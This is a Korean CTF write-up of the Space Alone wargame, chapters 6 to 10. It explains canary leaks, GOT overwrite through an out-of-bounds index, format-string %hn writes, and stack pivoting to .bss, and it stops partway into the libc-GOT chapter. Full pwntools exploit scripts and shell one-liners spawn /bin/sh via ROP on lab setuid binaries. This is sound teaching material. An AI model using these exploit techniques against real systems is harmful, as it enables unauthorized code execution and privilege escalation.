---
title: "Space Alone Write-up (3): Chapter 6-10 — Canary 릭, GOT Overwrite, FSB, Stack Pivot, 그리고 libc GOT"
date: "2026-12-14"
category: "CTF/Wargame"
tags: [Pwnable, CTF, Canary, GOT Overwrite, FSB, Stack Pivot, ROP, pwntools, LOB, Space Alone]
difficulty: "Intermediate"
readTime: "24 min read"
summary: "Space Alone Chapter 6-10 풀이, 올클리어 편. Chapter 6은 puts로 카나리와 libc를 흘린 뒤 카나리를 복원하는 ret2libc, Chapter 7은 음수 인덱스로 __stack_chk_fail@got을 ret로 바꿔 카나리 검사를 없애는 방법, Chapter 8은 printf 한 줄(%4694c%10$hn)로 끝나는 FSB, Chapter 9는 saved rbp를 .bss로 돌려 read를 다시 타는 스택 피벗, Chapter 10은 보호기법이 전부 켜진 바이너리에서 libc 자신의 strlen GOT를 system으로 덮는 과정을 측정값과 함께 기록한다."
---

[2편(Chapter 3-5)](/writeups/space-alone-ch3-5/)에 이어지는 마지막 편이다. 환경과 진행 방식(setuid 체인, `status`/`next`)은 [1편](/writeups/space-alone-ch1-2/)에 있다. 이번 다섯 챕터는 각각 다른 방법으로 보호기법을 넘는다. 카나리를 값째로 읽어서 넘고, 카나리 검사 함수를 바꿔치기해서 넘고, 포맷 스트링으로 넘고, 스택을 옮겨서 넘고, 마지막에는 바이너리에 쓸 곳이 한 군데도 없어서 libc 안쪽을 건드린다.

> 챕터별 계정/바이너리: Chapter 6 `Crisis_at_the_Vault` / `prob`, Chapter 7 `Wired_at_the_Vault` / `got`, Chapter 8 `Awakening_in_the_Dark` / `fsb`, Chapter 9 `On_the_Edge_of_Time` / `pivot`, Chapter 10 `The_Cure_Within_Reach` / `final`.
> 스포일러 방지를 위해 각 챕터 비밀번호는 캡처·본문에서 전부 제외했다. Chapter 8의 `flag` 내용은 곧 Chapter 9 비밀번호라서 그것도 가렸다.

---

## 먼저 알아야 할 것

이번 편에 계속 나오는 개념 네 개를 먼저 적어 둔다. 2편까지 읽었다면 건너뛰어도 된다.

### 카나리

통장 맨 뒷장에 은행이 도장을 하나 찍어 두고, 통장을 돌려받을 때 그 도장이 그대로인지 본다고 하자. 누가 앞장부터 낙서를 하다가 뒷장까지 넘어가면 도장이 뭉개지고, 은행은 그 통장을 받지 않는다. 프로그램에서는 이 도장을 **카나리(canary)** 라고 부른다. 함수가 시작할 때 버퍼와 리턴 주소 사이에 무작위 8바이트를 써 두고, 함수가 끝날 때 값이 바뀌었으면 `__stack_chk_fail`을 불러 프로그램을 죽인다.

64비트 리눅스의 카나리는 가장 낮은 바이트가 항상 `0x00`이다. 예를 들어 카나리가 `0xb0f505e40e2bc100`이면 메모리에는 `00 c1 2b 0e e4 05 f5 b0` 순서로 놓인다. 문자열 출력 함수는 `00`을 만나면 멈추므로, 버퍼를 꽉 채워도 카나리 앞에서 출력이 끊긴다. 이 `00` 한 바이트를 다른 값으로 덮으면 뒤의 7바이트가 따라 나온다. Chapter 6이 이 방법을 쓴다.

### GOT

전화를 걸 때마다 번호를 외우는 대신 수첩에 "피자집: 042-…"이라고 적어 두고 수첩을 보고 건다고 하자. 누가 수첩의 번호를 치킨집 번호로 고쳐 놓으면, 나는 피자집에 건다고 생각하면서 치킨집에 전화하게 된다. 프로그램이 `puts` 같은 라이브러리 함수를 부를 때 보는 수첩이 **GOT(Global Offset Table)** 다. 칸마다 함수의 실제 주소가 8바이트씩 적혀 있고, 프로그램은 그 칸에 적힌 주소로 점프한다.

GOT의 `__stack_chk_fail` 칸에 `0x7f…` 대신 `0x40101a`(아무 일도 안 하고 돌아오는 `ret` 명령의 주소)를 써 두면, 카나리가 깨져서 `__stack_chk_fail`이 불려도 아무 일 없이 돌아온다. Chapter 7이 이렇게 한다. GOT를 쓸 수 있는지는 RELRO 설정에 달려 있다. Partial RELRO면 쓸 수 있고 Full RELRO면 읽기 전용이다.

### 포맷 스트링과 %n

`printf("%d점", score)`에서 `%d`는 "다음 인자를 숫자로 찍어라"라는 지시다. 그런데 `printf(buf)`처럼 사용자 입력을 그대로 첫 인자로 넘기면, 입력에 든 `%`가 지시로 해석된다. 이것을 **포맷 스트링 버그(FSB)** 라고 한다. 인자를 넘긴 적이 없는데도 `printf`는 인자가 있을 자리(레지스터, 그다음 스택)를 읽어서 찍는다. `%p`를 넣으면 스택에 있는 값이 화면에 나온다.

쓰기는 `%n`으로 한다. `%n`은 "지금까지 출력한 글자 수를, 인자가 가리키는 주소에 써라"라는 지시다. `printf("AAAA%n", &x)`를 실행하면 4글자를 찍은 뒤라 `x`에 4가 들어간다. `%4694c`는 4694글자를 출력하므로, 그 뒤의 `%hn`은 2바이트 크기로 4694(`0x1256`)를 쓴다. `%10$hn`처럼 숫자와 `$`를 붙이면 10번째 인자를 골라 쓴다. Chapter 8과 10이 이 방법으로 GOT를 덮는다.

### leave; ret과 스택 피벗

함수는 끝날 때 `leave; ret`을 실행한다. `leave`는 두 동작이다. `rsp`에 `rbp` 값을 넣고(`mov rsp, rbp`), 스택에서 8바이트를 꺼내 `rbp`에 넣는다(`pop rbp`). 그다음 `ret`이 8바이트를 더 꺼내 그 주소로 점프한다.

`rbp`가 `0x404f00`인 상태에서 `leave; ret`이 실행되면 `rsp`는 `0x404f00`이 되고, 거기서 8바이트를 꺼내 `rbp`에 넣은 뒤(`rsp`는 `0x404f08`), `0x404f08`에 적힌 주소로 점프한다. 즉 `rbp`만 내 마음대로 정할 수 있으면 스택 자체를 원하는 메모리로 옮길 수 있다. 이것을 **스택 피벗(stack pivot)** 이라고 한다. 오버플로우로 저장된 rbp를 덮을 수 있으니, 리턴 주소 뒤 공간이 모자랄 때 넓은 곳으로 이사하는 용도로 쓴다. Chapter 9가 이 방법이다.

---

## Chapter 6 — Crisis_at_the_Vault (Canary, BOF)

![Chapter 6 홈: prob가 setuid이고 소유자가 다음 계정(Wired_at_the_Vault)이다. checksec은 Canary found, NX enabled, No PIE](/writeups/sa-ch6-files.png)

### 소스 분석

`prob.c`는 일기장 프로그램이다. 일기 다섯 쪽과 숨은 쪽 하나를 지역 변수로 두고, 그 주소를 `diary[]` 배열에 넣어 인덱스로 읽고 쓴다.

```c
char page5[] = "At that moment, a zombie suddenly attacked me.\nAs I checked ...";
char hidden[] = "Failed, failed, failed, failed, failed, faile... itchy, tasty";
char* diary[] = {page1, page2, page3, page4, page5, hidden};
...
if (ch == 1){
    ...
    puts(diary[index]);               // 42행
}
else if (ch == 2){
    ...
    read(0, diary[index], 0x100);     // 52행
}
```

52행은 고른 쪽에 0x100(256)바이트를 읽는다. `page5`가 147바이트이고 나머지도 그 안팎이라서, 어느 쪽을 골라도 버퍼 밖까지 쓴다. 42행은 같은 쪽을 `puts`로 찍는다. `read`는 끝에 `00`을 붙이지 않으므로, 버퍼를 넘치게 채운 뒤 `puts`로 읽으면 버퍼 뒤에 있던 스택 값이 같이 나온다. 쓰기와 읽기를 몇 번이든 반복할 수 있다는 점이 이 문제의 재료다.

### 어느 쪽이 카나리 옆에 있나

소스에서는 `page1`부터 `hidden`까지 차례로 선언돼 있지만, 스택에 놓이는 순서는 컴파일러가 정한다. `main`이 `diary[]`를 채우는 부분만 뽑아 봤다.

![main이 diary[0]~diary[5]에 각 버퍼 주소를 넣는 lea/mov 여섯 쌍](/writeups/sa-ch6-layout.png)

`lea rax,[rbp-0x…]`가 버퍼 위치이고, 바로 아래 `mov [rbp-0x300 …],rax`가 그 주소를 넣는 `diary` 칸이다.

| 인덱스 | 버퍼 | 위치 |
|---|---|---|
| 0 | page1 | `rbp-0x1c0` |
| 1 | page2 | `rbp-0x290` |
| 2 | page3 | `rbp-0x130` |
| 3 | page4 | `rbp-0x230` |
| 4 | page5 | `rbp-0xa0` |
| 5 | hidden | `rbp-0x2d0` |

맨 마지막에 선언한 `hidden`이 가장 낮은 주소에 있고, `rbp`에 가장 가까운 것은 인덱스 4(`page5`)다. 카나리는 `rbp-0x8`에 있으니 `page5`에서 세면 이렇다.

- 카나리까지 `0xa0 - 0x8 = 0x98`(152바이트)
- 저장된 rbp까지 `0xa0`(160바이트)
- 리턴 주소까지 `0xa8`(168바이트)

256바이트를 쓸 수 있으니 리턴 주소 뒤로 `0x100 - 0xa8 = 0x58`, 8바이트 슬롯 11개가 남는다. Chapter 5처럼 스택을 옮길 필요가 없다.

### 카나리를 손으로 흘려 보기

스크립트를 짜기 전에 셸에서 직접 확인했다. 인덱스 4에 `A` 153개(0x98 + 1)를 써서 카나리의 `00` 바이트를 덮고, 같은 쪽을 읽는다.

```bash
(printf '2\n4\n'; sleep 0.3; python3 -c "print('A'*153, end='')"; sleep 0.3; printf '1\n4\n3\n') | ./prob | tail -8 | xxd | tail -12
```

![A 153개 직후에 c1 2b 0e e4 05 f5 b0 일곱 바이트(카나리)와 01(저장된 rbp)이 따라 나온다. 맨 위에는 stack smashing detected](/writeups/sa-ch6-canary-leak.png)

`41`이 끝난 직후의 `c1 2b 0e e4 05 f5 b0` 일곱 바이트가 카나리의 나머지다. 앞에 `00`을 붙여 리틀엔디언으로 읽으면 이 실행의 카나리는 `0xb0f505e40e2bc100`이다. 그 뒤의 `01`은 `main`의 저장된 rbp인데 값이 1이라 한 바이트만 찍히고 끝났다. 맨 위의 `*** stack smashing detected ***`는 카나리를 망가뜨린 채 메뉴 3번으로 나가서 뜬 것이다.

### libc 주소 흘리기

같은 방법으로 리턴 주소 직전(168바이트)까지 채우면 `main`의 리턴 주소가 나온다. `main`은 libc의 `__libc_start_call_main`이 부르므로 이 주소는 libc 안쪽이다.

여기서 조금 헤맸다. `xxd` 출력에서 해당 줄을 `sed -n '11,12p'`처럼 줄 번호로 뽑으려 했는데 세 번 연달아 엉뚱한 줄이 나왔다. `B`가 들어간 마지막 줄을 `grep`으로 잡도록 바꾸고서야 보였다.

```bash
(printf '2\n4\n'; sleep 0.3; python3 -c "print('B'*168, end='')"; sleep 0.3; printf '1\n4\n3\n') | ./prob | tail -8 | xxd | grep -A1 "4242" | tail -2
```

![B 168개 직후의 여섯 바이트 90 1d eb 7c 82 7f가 main의 리턴 주소다](/writeups/sa-ch6-libc-leak.png)

`90 1d eb 7c 82 7f`를 뒤에서부터 읽으면 `0x7f827ceb1d90`이다. 빼야 할 오프셋은 pwntools가 알려 준다.

```bash
$ python3 -c "from pwn import *; l=ELF('/lib/x86_64-linux-gnu/libc.so.6',checksec=False); print(hex(l.libc_start_main_return))"
0x29d90
```

`0x7f827ceb1d90 - 0x29d90 = 0x7f827ce88000`. ASLR 때문에 주소는 매번 바뀌지만 libc는 4KB 단위로 놓이므로 베이스의 아래 세 자리는 늘 `000`이어야 한다. 그렇게 나왔으니 오프셋이 맞다.

### 익스플로잇

한 프로세스 안에서 쓰기 세 번, 나가기 한 번이다. 카나리를 릭하고, 리턴 주소를 릭하고, 마지막 쓰기에서 카나리를 원래 값으로 되돌려 놓으면서 리턴 주소 뒤에 `pop rdi; ret` → `"/bin/sh"` → `ret` → `system`을 깐다. 중간의 `ret` 하나는 `system`에 들어갈 때 스택을 16바이트 경계에 맞추려고 넣었다. 가젯은 libc에서 찾았다.

```python
from pwn import *
context.arch = "amd64"

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
p = process("./prob")

def write(data):                       # 메뉴 2: diary[4](page5)에 쓰기
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"index (0~4) : ", b"4")
    p.sendafter(b"content > ", data)

def read():                            # 메뉴 1: diary[4] 출력
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"index (0~4) : ", b"4")
    return p.recvuntil(b"\n1. read diary", drop=True)

# 1) 카나리 릭: page5(rbp-0xa0)에서 카나리(rbp-0x8)까지 0x98, 널 바이트 하나 더
write(b"A" * 0x99)
canary = u64(b"\x00" + read()[0x99:0x99 + 7])
log.success(f"canary = {canary:#x}")

# 2) libc 릭: 리턴 주소(rbp+0x8)까지 0xa8
write(b"B" * 0xa8)
ret_addr = u64(read()[0xa8:0xa8 + 6].ljust(8, b"\x00"))
base = ret_addr - libc.libc_start_main_return
log.success(f"ret = {ret_addr:#x}, libc base = {base:#x}")
assert base & 0xfff == 0

# 3) 카나리 복원 + ret2libc
rop = ROP(libc)
pop_rdi = base + rop.find_gadget(["pop rdi", "ret"])[0]
ret     = base + rop.find_gadget(["ret"])[0]
binsh   = base + next(libc.search(b"/bin/sh\x00"))
system  = base + libc.sym["system"]

payload  = b"A" * 0x98 + p64(canary) + p64(0)        # 버퍼 + 카나리 + 저장된 rbp
payload += p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)
write(payload)

# 4) 메뉴 3 -> main 리턴 -> ROP
p.sendlineafter(b"> ", b"3")
p.interactive()
```

![ex.py 실행: canary와 libc base가 찍히고 Ok let's go! 뒤에 uid=507(Wired_at_the_Vault)](/writeups/sa-ch6-shell.png)

카나리는 `00`으로, 리턴 주소는 `d90`으로, libc 베이스는 `000`으로 끝난다. 손으로 본 것과 같은 모양이다.

---

## Chapter 7 — Wired_at_the_Vault (OOB, GOT Overwrite)

### 소스 분석

`got.c`는 짧다.

```c
unsigned long long wire[100];

void startup(){
    puts("Hope the car starts!");
    char wish[0x100];
    read(0, wish, 0x200);                       // 0x100 버퍼에 0x200
}
...
        if (select == 1){
            printf("number : ");
            scanf("%d", &select);
            getchar();
            printf("value : ");
            scanf("%llu", &wire[select]);       // select 검사 없음
        }else if (select == 2){
            startup();
        }
```

메뉴 1은 `wire[select]`에 8바이트 숫자를 쓰는데 `select`가 0~99인지 보지 않는다. `wire`는 전역 배열이라 음수를 넣으면 그보다 낮은 주소에 쓴다. 메뉴 2의 `startup()`은 0x100 버퍼에 0x200을 읽는 오버플로우다. `checksec`은 Partial RELRO, Canary found, NX, No PIE였다.

Chapter 6과 달리 이 프로그램은 내 입력을 다시 찍어 주지 않는다. 카나리를 읽을 방법이 없으니, 카나리가 틀렸을 때 불리는 함수 쪽을 건드리기로 했다.

### wire 아래에 뭐가 있나

![objdump -R로 본 GOT(__stack_chk_fail은 0x404020), wire는 0x404080, 바이너리 안의 pop rdi ; ret과 ret 가젯](/writeups/sa-ch7-got.png)

`wire`는 `0x404080`이고 GOT는 그 바로 아래 `0x404018`~`0x404048`에 있다. `__stack_chk_fail`의 칸은 `0x404020`이다. `wire[i]`의 주소는 `0x404080 + 8*i`이므로

`(0x404020 - 0x404080) / 8 = -0x60 / 8 = -12`

`wire[-12]`가 `__stack_chk_fail@got`이다. 여기에 `ret` 가젯 주소 `0x40101a`를 쓴다. `scanf("%llu")`로 받으니 십진수 `4198426`으로 넣어야 한다. `pop rdi ; ret`(`0x4011fe`)도 바이너리 안에 있어서 그 뒤의 ROP는 평범하게 된다.

### 카나리 검사가 사라지는지 확인

같은 300바이트를 GOT를 건드리지 않고 한 번, `wire[-12]`를 바꾼 뒤 한 번 넣어 봤다.

![위: 그냥 넘치면 stack smashing detected. 아래: wire[-12]=4198426 뒤에는 같은 입력에 그 메시지가 없다. 맨 아래는 startup의 버퍼 위치 rbp-0x110](/writeups/sa-ch7-chkfail.png)

첫 번째는 `*** stack smashing detected ***`가 뜨고, 두 번째는 그 줄이 없다. 카나리 비교는 여전히 실패하지만 `call __stack_chk_fail`이 `ret` 한 줄로 가서 바로 돌아오고, 그다음 명령인 `leave; ret`이 그대로 실행된다.

같은 캡처 아래쪽이 `startup`의 버퍼 위치다. `lea rax,[rbp-0x110]`이므로 리턴 주소까지는 `0x110 + 8 = 0x118`(280바이트)이다. 버퍼가 0x100이라 0x108일 거라고 짐작했는데, 카나리 8바이트와 정렬용 8바이트가 끼어 있었다.

### 익스플로잇

GOT는 프로세스가 끝날 때까지 바뀐 채로 있으니 `wire[-12]`는 한 번만 쓰면 된다. 그 뒤 `startup`을 두 번 넘친다. 첫 번째는 `puts(puts@got)`로 `puts`의 실제 주소를 찍게 하고 `main`으로 돌아오고, 두 번째에 `system("/bin/sh")`를 부른다.

```python
from pwn import *
context.arch = "amd64"

e    = ELF("./got", checksec=False)
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
p    = process("./got")

pop_rdi = 0x4011fe
ret     = 0x40101a
OFF     = 0x118                                  # wish = rbp-0x110, 리턴 주소 = rbp+8

# 1) OOB: wire[-12] = __stack_chk_fail@got <- ret 가젯
idx = (e.got["__stack_chk_fail"] - e.sym["wire"]) // 8
log.info(f"index = {idx}")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"number : ", str(idx).encode())
p.sendlineafter(b"value : ", str(ret).encode())

# 2) 1차 BOF: puts(puts@got)로 libc 릭 후 main 복귀
p.sendlineafter(b"> ", b"2")
payload  = b"A" * OFF
payload += p64(pop_rdi) + p64(e.got["puts"]) + p64(e.plt["puts"]) + p64(e.sym["main"])
p.sendafter(b"Hope the car starts!\n", payload)
leak = u64(p.recvuntil(b"\nKill switch", drop=True)[-6:].ljust(8, b"\x00"))
base = leak - libc.sym["puts"]
log.success(f"puts = {leak:#x}, libc base = {base:#x}")
assert base & 0xfff == 0

# 3) 2차 BOF: system("/bin/sh")
p.sendlineafter(b"> ", b"2")
payload  = b"A" * OFF
payload += p64(pop_rdi) + p64(base + next(libc.search(b"/bin/sh\x00")))
payload += p64(ret) + p64(base + libc.sym["system"])
p.sendafter(b"Hope the car starts!\n", payload)
p.interactive()
```

![ex.py 실행: index = -12, puts 릭과 libc base가 찍히고 uid=508(Awakening_in_the_Dark)](/writeups/sa-ch7-shell.png)

Chapter 6과 7은 같은 카나리를 반대 방향에서 넘는다. 6은 값을 읽어서 그대로 다시 써 줬고, 7은 값을 모르는 채로 검사 결과를 무시하게 만들었다.

---

## Chapter 8 — Awakening_in_the_Dark (FSB)

![Chapter 8 홈: fsb가 setuid(소유자 On_the_Edge_of_Time)이고, 같은 소유자만 읽을 수 있는 8바이트 flag 파일이 있다](/writeups/sa-ch8-files.png)

### 소스 분석

홈에 `flag` 파일이 있는데 권한이 `-r--------`에 소유자가 다음 계정이라 직접 못 읽는다. `fsb.c`에는 이 파일을 읽어 주는 함수가 있지만 어디서도 부르지 않는다.

```c
void open_emergency_medicine(){
	char buf[30];
	int fd = open("flag" , O_RDONLY);
	read(fd,buf,20);
	printf("%s\n",buf);
	close(fd);
}
...
			case 1:
				memset(buf,0,0x100);
				read(0, buf, 0x9f);
				printf(buf);                                  // 포맷 스트링 버그
				if(strstr(buf, "Painkiller") || strstr(buf, "Morphine") || strstr(buf, "ibuprofen")){
					exitst_or_not = (int *)empty;
				}
				break;
```

메뉴 1이 입력을 `printf(buf)`로 그대로 넘긴다. `Makefile`의 옵션은 `-no-pie`뿐이고 `checksec`은 Partial RELRO, No PIE였다. 주소가 고정이고 GOT를 쓸 수 있다.

`printf(buf)` 바로 다음 줄에서 `strstr`이 불린다. `strstr`의 GOT 칸을 `open_emergency_medicine` 주소로 바꾸면 `printf`가 끝나자마자 그 함수가 실행된다. `fsb`는 setuid라 그 안에서 여는 `flag`는 읽힌다.

`puts`나 `printf`의 GOT를 고르지 않은 이유가 있다. `open_emergency_medicine`이 결과를 찍을 때 그 함수들을 쓰기 때문에, 그 칸을 바꾸면 자기 자신을 끝없이 다시 부른다. `strstr`은 그 함수 안에서 쓰이지 않는다.

### 내 입력이 몇 번째 인자인가

`AAAAAAAA` 뒤에 `%p`를 열 개 붙여 넣어 봤다.

```
$ (printf '1\n'; sleep 0.3; printf 'AAAAAAAA.%%p.%%p.%%p.%%p.%%p.%%p.%%p.%%p.%%p.%%p\n'; sleep 0.3; printf '3\n') | ./fsb | grep AAAA
> AAAAAAAA.0x7ffef7da7ed0.0x9f.0x7f31397a17e2.0x1999999999999999.(nil).0x100300000.0x4012ea.0x4141414141414141.0x252e70252e70252e.0x2e70252e70252e70
```

8번째 `%p`가 `0x4141414141414141`이다. `buf`의 첫 8바이트가 8번째 인자 자리에 있다. 앞의 다섯 개는 레지스터(rsi, rdx, rcx, r8, r9)이고 6번째부터 스택인데, 7번째의 `0x4012ea`는 `exist` 함수 주소가 든 `exitst_or_not` 포인터다.

```
$ objdump -R fsb | grep strstr; nm fsb | grep open_emergency
0000000000404060 R_X86_64_JUMP_SLOT  strstr@GLIBC_2.2.5
0000000000401256 T open_emergency_medicine
```

`0x404060`에 `0x401256`을 써야 한다.

### 페이로드 계산

`strstr`은 이 시점까지 한 번도 불린 적이 없어서, GOT 칸에는 아직 libc 주소가 아니라 바이너리 안의 PLT 주소 `0x4010…`이 들어 있다. 위쪽 바이트 `0x40`은 이미 같으므로 아래 2바이트만 `0x1256`으로 바꾸면 된다. `%hn` 한 번으로 끝난다.

`0x1256`은 십진수 4694다. `%4694c`로 4694글자를 찍고 `%hn`으로 그 수를 쓴다. 주소 `0x404060`에는 `00` 바이트가 들어 있어서 앞에 두면 `printf`가 거기서 읽기를 멈춘다. 그래서 주소를 맨 뒤에 둔다.

| 위치 | 내용 | 인자 번호 |
|---|---|---|
| 0~15 | `%4694c%10$hnAAAA` (지시 12글자 + 맞춤용 `A` 4개) | 8, 9 |
| 16~23 | `60 40 40 00 00 00 00 00` (`0x404060`) | 10 |

앞의 16바이트가 인자 두 칸(8, 9번째)을 차지하니 주소는 10번째 인자가 되고, 그래서 `%10$hn`이다. 맞춤용 `AAAA`는 `%hn` 뒤에 있어서 쓰는 값에 영향이 없다.

### 실행

pwntools 없이 `printf` 한 줄로 보냈다.

```
$ (printf '1\n'; sleep 0.3; printf '%%4694c%%10$hnAAAA\x60\x40\x40\x00\x00\x00\x00\x00'; sleep 0.3; printf '3\n') | ./fsb | tail -6
(flag 내용 — Chapter 9 비밀번호라 가림)

1. search medicine
2. take medicine
3. quit
> Goodbye
```

`flag`의 내용이 찍혔고, 그 값이 Chapter 9 비밀번호였다. 이 챕터는 셸을 따지 않고 `next`에 그 값을 넣어 넘어갔다.

---

## Chapter 9 — On_the_Edge_of_Time (Stack Pivot)

![Chapter 9 홈: pivot이 setuid이고 소유자가 다음 계정(The_Cure_Within_Reach)이다](/writeups/sa-ch9-files.png)

### 소스 분석

```c
int loop = 0;

void gadget() {
    asm("pop %rdi; ret");
    asm("pop %rsi; pop %r15; ret");
    asm("pop %rdx; ret");
}

int main(void)
{
    init();
    char buf[0x30];
    ...
    if (loop)
    {
        puts("Goobye, Sir");
        exit(-1);
    }
    loop = 1;

    read(0, buf, 0x70);
    return 0;
}
```

`Makefile`의 옵션은 `-fno-stack-protector -z now -no-pie`다. 카나리가 없어서 오버플로우는 바로 되지만, `-z now`(Full RELRO) 때문에 GOT는 읽기 전용이다. Chapter 7, 8의 방법은 못 쓴다.

걸리는 점이 두 가지다. 첫째, 공간이 좁다. 버퍼가 `rbp-0x30`이라 리턴 주소까지 0x38이고, 그 뒤로 `0x70 - 0x38 = 0x38`, 슬롯 7개뿐이다. 둘째, `loop` 변수 때문에 "libc를 릭하고 `main`으로 돌아가 한 번 더 넘친다"가 안 된다. 두 번째로 `main`에 들어오면 `Goobye, Sir`를 찍고 `exit`한다.

### main의 중간으로 돌아가기

```
  401260:       48 8d 45 d0             lea    rax,[rbp-0x30]
  401264:       ba 70 00 00 00          mov    edx,0x70
  401269:       48 89 c6                mov    rsi,rax
  40126c:       bf 00 00 00 00          mov    edi,0x0
  401271:       e8 0a fe ff ff          call   401080 <read@plt>
  401276:       b8 00 00 00 00          mov    eax,0x0
  40127b:       c9                      leave
  40127c:       c3                      ret
0x000000000040127b : leave ; ret
0x000000000040117d : pop rbp ; ret
0x00000000004011e5 : pop rdi ; ret
0x00000000004011eb : pop rdx ; ret
```

`0x401260`은 `loop` 검사보다 뒤에 있다. 이 줄로 돌아오면 `exit`에 걸리지 않고 `read`를 한 번 더 한다. 그리고 `read`가 쓸 주소를 `rbp-0x30`으로 잡는다. `rbp`를 기준으로 삼으니, `rbp`를 바꿔 두면 `read`가 쓰는 곳이 바뀐다. 길이 `0x70`도 스스로 다시 넣는다.

첫 오버플로우에서 저장된 rbp 자리에 `.bss` 주소를 써 두면, `main`의 `leave`가 그 값을 `rbp`에 넣는다. 그 상태로 `0x401260`에 돌아오면 두 번째 입력은 `.bss`에 기록되고, 이어지는 `leave; ret`이 `rsp`를 `.bss`로 옮긴다. 방금 써 둔 체인이 거기서 실행된다.

### 두 번의 입력

1차 입력은 원래 스택에 쓴다.

| 오프셋 | 값 | 역할 |
|---|---|---|
| 0x00~0x2f | `A` × 0x30 | 버퍼 |
| 0x30 | `0x404f00` | 저장된 rbp. `leave` 뒤 `rbp`가 이 값이 된다 |
| 0x38 | `pop rdi` → `puts@got` → `puts@plt` | `puts`의 실제 주소 출력 |
| 0x50 | `0x401260` | `read` 재실행. 쓰는 곳은 `0x404f00 - 0x30 = 0x404ed0` |

2차 입력은 `.bss`의 `0x404ed0`에 기록된다.

| 오프셋 | 값 | 역할 |
|---|---|---|
| 0x00~0x2f | `B` × 0x30 | 채우기 |
| 0x30 | 0 | `leave`가 꺼내 가는 rbp |
| 0x38 | `pop rdi`→`"/bin/sh"`, `pop rsi`→0, `pop rdx`→0, `execve` | 7슬롯 |

`0x404f00`을 고른 이유는 이렇다. 쓸 수 있는 메모리는 `0x404000`~`0x405000` 한 페이지뿐이고, Full RELRO라 그 아래 `0x403000` 페이지는 읽기 전용이다. 스택은 낮은 주소 쪽으로 자라므로 페이지의 위쪽에 자리를 잡아야 함수들이 쓸 여유가 생긴다.

같은 이유로 `system` 대신 `execve`를 불렀다. `system`은 안에서 스택을 많이 쓰는데 `.bss` 스택은 아래로 0xf00바이트 남짓이라 읽기 전용 페이지까지 내려가 죽을 수 있다. `execve`는 시스템 콜 하나라 스택을 거의 쓰지 않는다. 대신 인자 세 개를 모두 채워야 해서 7슬롯이 꽉 찬다. 바이너리의 `pop rsi; pop r15; ret`을 쓰면 8슬롯이 되어 넘치므로, `pop rsi; ret`은 libc에서 가져왔다.

### 익스플로잇

```python
from pwn import *
context.arch = "amd64"

e    = ELF("./pivot", checksec=False)
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
p    = process("./pivot")

pop_rdi    = 0x4011e5
pop_rdx    = 0x4011eb
read_again = 0x401260          # lea rax,[rbp-0x30]; read(0, rax, 0x70); leave; ret
new_rbp    = 0x404f00          # 쓰기 가능한 페이지(0x404000~0x405000)의 위쪽

# 1차: 저장된 rbp = bss, puts(puts@got) 릭, read 재실행
payload  = b"A" * 0x30 + p64(new_rbp)
payload += p64(pop_rdi) + p64(e.got["puts"]) + p64(e.plt["puts"]) + p64(read_again)
p.sendafter(b"laboratory.\n", payload)
leak = u64(p.recvline()[:-1].ljust(8, b"\x00"))
base = leak - libc.sym["puts"]
log.success(f"puts = {leak:#x}, libc base = {base:#x}")
assert base & 0xfff == 0

# 2차: new_rbp-0x30에 기록되고, leave; ret으로 rsp가 bss로 넘어온다
pop_rsi = base + ROP(libc).find_gadget(["pop rsi", "ret"])[0]
payload  = b"B" * 0x30 + p64(0)
payload += p64(pop_rdi) + p64(base + next(libc.search(b"/bin/sh\x00")))
payload += p64(pop_rsi) + p64(0)
payload += p64(pop_rdx) + p64(0)
payload += p64(base + libc.sym["execve"])
assert len(payload) <= 0x70    # 0x38 + 7슬롯 = 0x70, 딱 맞는다
sleep(0.3)
p.send(payload)
p.interactive()
```

![ex.py 실행: puts 릭과 libc base가 찍히고 uid=510(The_Cure_Within_Reach)](/writeups/sa-ch9-shell.png)

`status`가 알려 준 다음 비밀번호의 뜻이 이 풀이 그대로였다.

---

## Chapter 10 — The_Cure_Within_Reach (FSB, libc GOT Overwrite)

마지막 챕터다. 홈에는 setuid 바이너리 `final`(소유자 `epilogue`)과 소스, 그리고 `get_vaccine`이라는 프로그램이 있다. `get_vaccine.c`를 보면 `getuid()`가 511(`epilogue`)일 때만 엔딩을 출력한다. `final`에서 셸을 딴 뒤 그 셸에서 `get_vaccine`을 실행하는 것이 끝이다.

### 소스 분석

`final.c` 맨 위에 주석이 있다.

```c
/*
    Full mitigation
    Stack is unsafe & fprintf is Substitutional way of print string
    But you have writable place
*/
```

`checksec`은 Full RELRO, Canary found, NX enabled, PIE enabled였다. 전부 켜져 있다. 프로그램은 ID를 받고, ID에 따라 비밀번호를 받는다. 기회는 세 번(`count == 3`이면 종료)이다.

```c
char check_passwd(char *passwd, int mode) {
    ...
    access_log = fopen("access.log", "a");
    read(0, passwd, 100);
    switch(mode) {
    ...
    case 2:
        fprintf(access_log, "   Doctor   : ");
        fprintf(access_log, passwd);                 // (B) 파일로 나가는 FSB, 100바이트
        break;
    ...
}

char check_id(char *str_adr) {
    printf("Your ID : ");
    read(0, str_adr, 0x20);
    ...
}

int main(int argc, char const *argv[]) {
    char welcome[28] = "For vaccine, Enter One Time Passcode";
    char id_number[64];
    char password[0x40];
    ...
        case 2:
            // Doctor
            ...
            chk_pw = check_passwd(password, 2);
            break;
        case 3:
            printf(id_number);                       // (A) 화면에 나오는 FSB, 32바이트
            ...
        if(chk_pw == -1) {
            puts(password);                          // (C) 비밀번호가 틀리면 실행
        }
```

포맷 스트링 버그가 둘이다. (A)는 ID가 정해진 이름이 아닐 때의 `printf(id_number)`인데 입력이 0x20(32)바이트라 주소를 실어 쓰기에는 좁다. 읽는 용도다. (B)는 ID가 `Doctor`일 때의 `fprintf(access_log, passwd)`다. 출력이 화면이 아니라 `access.log` 파일로 가지만 `%n`으로 쓰는 것은 똑같이 되고, 100바이트를 받는다. 쓰는 용도다.

(C)가 방아쇠다. 비밀번호가 틀리면 `puts(password)`가 실행되는데, `password`는 내가 방금 넣은 100바이트다. `puts`는 문자열 길이를 알아내려고 안에서 `strlen(password)`를 부른다. 이 `strlen`을 `system`으로 바꿔 놓으면 `system(password)`가 된다.

